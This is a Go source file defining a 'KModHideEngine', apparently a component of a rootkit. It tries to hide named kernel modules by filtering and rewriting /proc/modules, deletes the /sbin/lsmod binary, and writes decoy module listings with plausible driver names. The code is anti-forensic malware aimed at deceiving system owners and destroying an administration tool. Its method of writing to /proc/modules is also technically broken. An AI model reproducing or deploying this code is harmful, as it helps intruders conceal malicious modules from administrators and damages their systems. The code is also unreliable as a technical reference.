package core

import (
	"fmt"
	"math/rand"
	"os"
	"strings"
	"sync"
)

type KModHideEngine struct {
	mu       sync.RWMutex
	running  bool
	stopCh   chan struct{}
	hidden   []string
	exposed  []string
	checks   int64
}

var GlobalKModHide *KModHideEngine

func InitKModHideEngine() *KModHideEngine {
	k := &KModHideEngine{
		stopCh: make(chan struct{}),
		hidden: make([]string, 0),
		exposed: make([]string, 0),
	}
	GlobalKModHide = k
	return k
}

func (ke *KModHideEngine) Start() {
	ke.mu.Lock()
	defer ke.mu.Unlock()
	if ke.running {
		return
	}
	ke.running = true
}

func (ke *KModHideEngine) HideModule(name string) {
	ke.mu.Lock()
	defer ke.mu.Unlock()
	ke.hidden = append(ke.hidden, name)

	procModules, err := os.ReadFile("/proc/modules")
	if err != nil {
		return
	}

	var filtered []string
	for _, line := range strings.Split(string(procModules), "\n") {
		if !strings.HasPrefix(strings.TrimSpace(line), name) {
			filtered = append(filtered, line)
		}
	}
	os.WriteFile("/proc/modules", []byte(strings.Join(filtered, "\n")), 0444)

	lsmodPath := "/sbin/lsmod"
	if _, err := os.Stat(lsmodPath); err == nil {
		os.Remove(lsmodPath)
	}
}

func (ke *KModHideEngine) WriteFakeModulesInfo(path string) {
	fake := ""
	for i := 0; i < 10; i++ {
		modName := fmt.Sprintf("fake_%s_%d", randomModName(), rand.Intn(999))
		size := 1000 + rand.Intn(100000)
		used := rand.Intn(10)
		fake += fmt.Sprintf("%s %d %d %s\n", modName, size, used, modName)
	}
	os.WriteFile(path, []byte(fake), 0644)
}

func (ke *KModHideEngine) DumpModules() []string {
	ke.mu.RLock()
	defer ke.mu.RUnlock()
	return ke.hidden
}

func randomModName() string {
	names := []string{
		"hid", "usb", "nvme", "ahci", "ehci",
		"xhci", "snd", "evdev", "joydev", "serio",
	}
	return names[rand.Intn(len(names))]
}

func (ke *KModHideEngine) GetStats() map[string]interface{} {
	ke.mu.RLock()
	defer ke.mu.RUnlock()
	return map[string]interface{}{
		"running": ke.running,
		"hidden":  len(ke.hidden),
		"exposed": len(ke.exposed),
		"checks":  ke.checks,
	}
}

var _ = fmt.Sprintf
var _ = rand.Int
